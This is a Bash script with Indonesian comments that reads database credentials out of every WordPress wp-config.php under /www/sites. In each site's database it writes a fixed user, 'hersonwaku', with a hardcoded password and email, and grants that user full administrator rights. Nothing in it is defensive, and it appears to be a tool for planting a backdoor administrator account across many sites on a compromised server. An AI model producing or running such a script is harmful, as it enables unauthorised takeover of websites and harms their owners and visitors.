#!/bin/bash
#
# add.sh — Menambahkan user 'hersonwaku' sebagai administrator WordPress
#          di semua domain di /www/sites/*/
#
# Jalankan sebagai root:  sudo bash /tmp/add.sh
#

set -u

# ---------- Konfigurasi user baru ----------
NEW_USER_LOGIN="hersonwaku"
NEW_USER_PASS="kmzwa8awaa1a"
NEW_USER_EMAIL="hersonwaku711@gmail.com"
NEW_USER_NICE="hersonwaku"
NEW_USER_DISPLAY="hersonwaku"

# ---------- Cek dependency ----------
if ! command -v mysql >/dev/null 2>&1; then
    echo "[FATAL] mysql client tidak ditemukan. Install dulu:"
    echo "        apt-get install -y default-mysql-client   # Debian/Ubuntu"
    echo "        yum install -y mysql                      # RHEL/CentOS"
    exit 1
fi

if ! command -v grep >/dev/null 2>&1; then
    echo "[FATAL] grep tidak ditemukan."
    exit 1
fi

# Pastikan grep mendukung -P (PCRE). Kalau tidak, fallback ke sed.
if echo "test" | grep -oP "t" >/dev/null 2>&1; then
    GREP_PCRE=1
else
    GREP_PCRE=0
    echo "[WARN] grep -P tidak didukung. Akan pakai fallback sed."
fi

# ---------- Fungsi ekstraksi nilai define() dari wp-config.php ----------
extract_define() {
    local key="$1"
    local file="$2"
    if [ "$GREP_PCRE" -eq 1 ]; then
        grep -oP "define\(\s*['\"]${key}['\"]\s*,\s*['\"]\K[^'\"]+" "$file" 2>/dev/null | head -n1
    else
        sed -nE "s/.*define\(\s*['\"]${key}['\"]\s*,\s*['\"]([^'\"]+)['\"].*/\1/p" "$file" 2>/dev/null | head -n1
    fi
}

# ---------- Fungsi ekstraksi $table_prefix ----------
extract_prefix() {
    local file="$1"
    if [ "$GREP_PCRE" -eq 1 ]; then
        grep -oP "\\\$table_prefix\s*=\s*['\"]\K[^'\"]+" "$file" 2>/dev/null | head -n1
    else
        sed -nE "s/.*\\\$table_prefix\s*=\s*['\"]([^'\"]+)['\"].*/\1/p" "$file" 2>/dev/null | head -n1
    fi
}

# ---------- Fungsi mencari wp-config.php di dalam folder domain ----------
find_wp_config() {
    local domain_dir="$1"
    local candidate

    for candidate in \
        "${domain_dir}web/wp-config.php" \
        "${domain_dir}public_html/wp-config.php" \
        "${domain_dir}htdocs/wp-config.php" \
        "${domain_dir}private/wp-config.php" \
        "${domain_dir}wp-config.php"
    do
        if [ -f "$candidate" ]; then
            echo "$candidate"
            return 0
        fi
    done

    # Fallback: cari maksimal 4 level ke dalam
    candidate=$(find "$domain_dir" -maxdepth 4 -name "wp-config.php" -type f 2>/dev/null | head -n1)
    if [ -n "$candidate" ]; then
        echo "$candidate"
        return 0
    fi

    return 1
}

# ---------- Main loop ----------
TOTAL_OK=0
TOTAL_SKIP=0
TOTAL_FAIL=0

for domain_dir in /www/sites/*/; do
    domain_dir="${domain_dir%/}"   # buang trailing slash
    [ -d "$domain_dir" ] || continue

    config_file=$(find_wp_config "$domain_dir")

    if [ -z "$config_file" ]; then
        # tidak ada wp-config.php → skip diam-diam (bukan WordPress)
        TOTAL_SKIP=$((TOTAL_SKIP+1))
        continue
    fi

    echo "=================================================="
    echo "Memproses domain: $domain_dir"
    echo "[+] Config: $config_file"

    # --- 1. Ekstraksi kredensial DB ---
    DB_NAME=$(extract_define "DB_NAME"     "$config_file")
    DB_USER=$(extract_define "DB_USER"     "$config_file")
    DB_PASS=$(extract_define "DB_PASSWORD" "$config_file")
    DB_HOST=$(extract_define "DB_HOST"     "$config_file")

    # --- 2. Ekstraksi prefix tabel ---
    DB_PREFIX=$(extract_prefix "$config_file")
    [ -z "$DB_PREFIX" ] && DB_PREFIX="wp_"

    # --- 3. Pisahkan host:port ---
    DB_HOST_NAME="$DB_HOST"
    DB_PORT=""
    if [[ "$DB_HOST" == *:* ]]; then
        DB_HOST_NAME="${DB_HOST%%:*}"
        DB_PORT="${DB_HOST##*:}"
    fi
    [ -z "$DB_HOST_NAME" ] && DB_HOST_NAME="localhost"

    # Bangun argumen port untuk mysql client
    if [ -n "$DB_PORT" ]; then
        PORT_ARG="-P $DB_PORT"
    else
        PORT_ARG=""
    fi

    # --- 4. Validasi kredensial ---
    if [ -z "$DB_NAME" ] || [ -z "$DB_USER" ]; then
        echo "[-] Gagal membaca kredensial DB dari $config_file"
        echo "    DB_NAME='$DB_NAME'  DB_USER='$DB_USER'  DB_HOST='$DB_HOST'"
        TOTAL_FAIL=$((TOTAL_FAIL+1))
        continue
    fi

    echo "[+] Database: $DB_NAME | User: $DB_USER | Host: $DB_HOST_NAME${DB_PORT:+:$DB_PORT} | Prefix: $DB_PREFIX"

    USERS_TABLE="${DB_PREFIX}users"
    USERMETA_TABLE="${DB_PREFIX}usermeta"

    # --- 5. Cek apakah tabel users ada ---
    TABLE_CHECK=$(mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" \
                    -se "SHOW TABLES LIKE '$USERS_TABLE';" 2>/tmp/mysql_err_$$)

    if [ "$TABLE_CHECK" != "$USERS_TABLE" ]; then
        echo "[-] Tabel '$USERS_TABLE' tidak ditemukan di DB '$DB_NAME'. Lewati."
        if [ -s /tmp/mysql_err_$$ ]; then
            echo "    MySQL error: $(cat /tmp/mysql_err_$$ | head -n1)"
        fi
        rm -f /tmp/mysql_err_$$
        TOTAL_FAIL=$((TOTAL_FAIL+1))
        continue
    fi
    rm -f /tmp/mysql_err_$$

    # --- 6. Cek / buat user ---
    USER_ID=$(mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" \
                -se "SELECT ID FROM $USERS_TABLE WHERE user_login='$NEW_USER_LOGIN';" 2>/dev/null)

    if [ -n "$USER_ID" ]; then
        echo "[!] User '$NEW_USER_LOGIN' sudah ada (ID: $USER_ID). Update role..."
    else
        echo "[+] Menambahkan user '$NEW_USER_LOGIN'..."
        mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" 2>/tmp/mysql_err_$$ <<SQL
INSERT INTO $USERS_TABLE
    (user_login, user_pass, user_nicename, user_email, user_registered, user_status, display_name)
VALUES
    ('$NEW_USER_LOGIN', MD5('$NEW_USER_PASS'), '$NEW_USER_NICE', '$NEW_USER_EMAIL', NOW(), 0, '$NEW_USER_DISPLAY');
SQL

        if [ -s /tmp/mysql_err_$$ ]; then
            echo "[-] Gagal insert user: $(cat /tmp/mysql_err_$$ | head -n1)"
            rm -f /tmp/mysql_err_$$
            TOTAL_FAIL=$((TOTAL_FAIL+1))
            continue
        fi
        rm -f /tmp/mysql_err_$$

        USER_ID=$(mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" \
                    -se "SELECT ID FROM $USERS_TABLE WHERE user_login='$NEW_USER_LOGIN';" 2>/dev/null)
        echo "[+] User ditambahkan dengan ID: $USER_ID"
    fi

    if [ -z "$USER_ID" ]; then
        echo "[-] Tidak bisa mendapatkan USER_ID untuk '$NEW_USER_LOGIN'. Lewati."
        TOTAL_FAIL=$((TOTAL_FAIL+1))
        continue
    fi

    # --- 7. Set role administrator ---
    CAPS_KEY="${DB_PREFIX}capabilities"
    LEVEL_KEY="${DB_PREFIX}user_level"

    META_CHECK=$(mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" \
                    -se "SELECT COUNT(*) FROM $USERMETA_TABLE WHERE user_id='$USER_ID' AND meta_key='$CAPS_KEY';" 2>/dev/null)

    if [ "${META_CHECK:-0}" -gt 0 ]; then
        mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" 2>/tmp/mysql_err_$$ <<SQL
UPDATE $USERMETA_TABLE
   SET meta_value='a:1:{s:13:"administrator";b:1;}'
 WHERE user_id='$USER_ID' AND meta_key='$CAPS_KEY';
UPDATE $USERMETA_TABLE
   SET meta_value='10'
 WHERE user_id='$USER_ID' AND meta_key='$LEVEL_KEY';
SQL
    else
        mysql -h "$DB_HOST_NAME" $PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" 2>/tmp/mysql_err_$$ <<SQL
INSERT INTO $USERMETA_TABLE (user_id, meta_key, meta_value)
VALUES ('$USER_ID', '$CAPS_KEY',  'a:1:{s:13:"administrator";b:1;}');
INSERT INTO $USERMETA_TABLE (user_id, meta_key, meta_value)
VALUES ('$USER_ID', '$LEVEL_KEY', '10');
SQL
    fi

    if [ -s /tmp/mysql_err_$$ ]; then
        echo "[-] Gagal set role administrator: $(cat /tmp/mysql_err_$$ | head -n1)"
        rm -f /tmp/mysql_err_$$
        TOTAL_FAIL=$((TOTAL_FAIL+1))
        continue
    fi
    rm -f /tmp/mysql_err_$$

    echo "[SUKSES] '$NEW_USER_LOGIN' = administrator di DB '$DB_NAME' (prefix: $DB_PREFIX)"
    TOTAL_OK=$((TOTAL_OK+1))
done

echo "=================================================="
echo "Selesai."
echo "  Sukses : $TOTAL_OK"
echo "  Gagal  : $TOTAL_FAIL"
echo "  Skip   : $TOTAL_SKIP  (bukan WordPress / wp-config.php tidak ditemukan)"
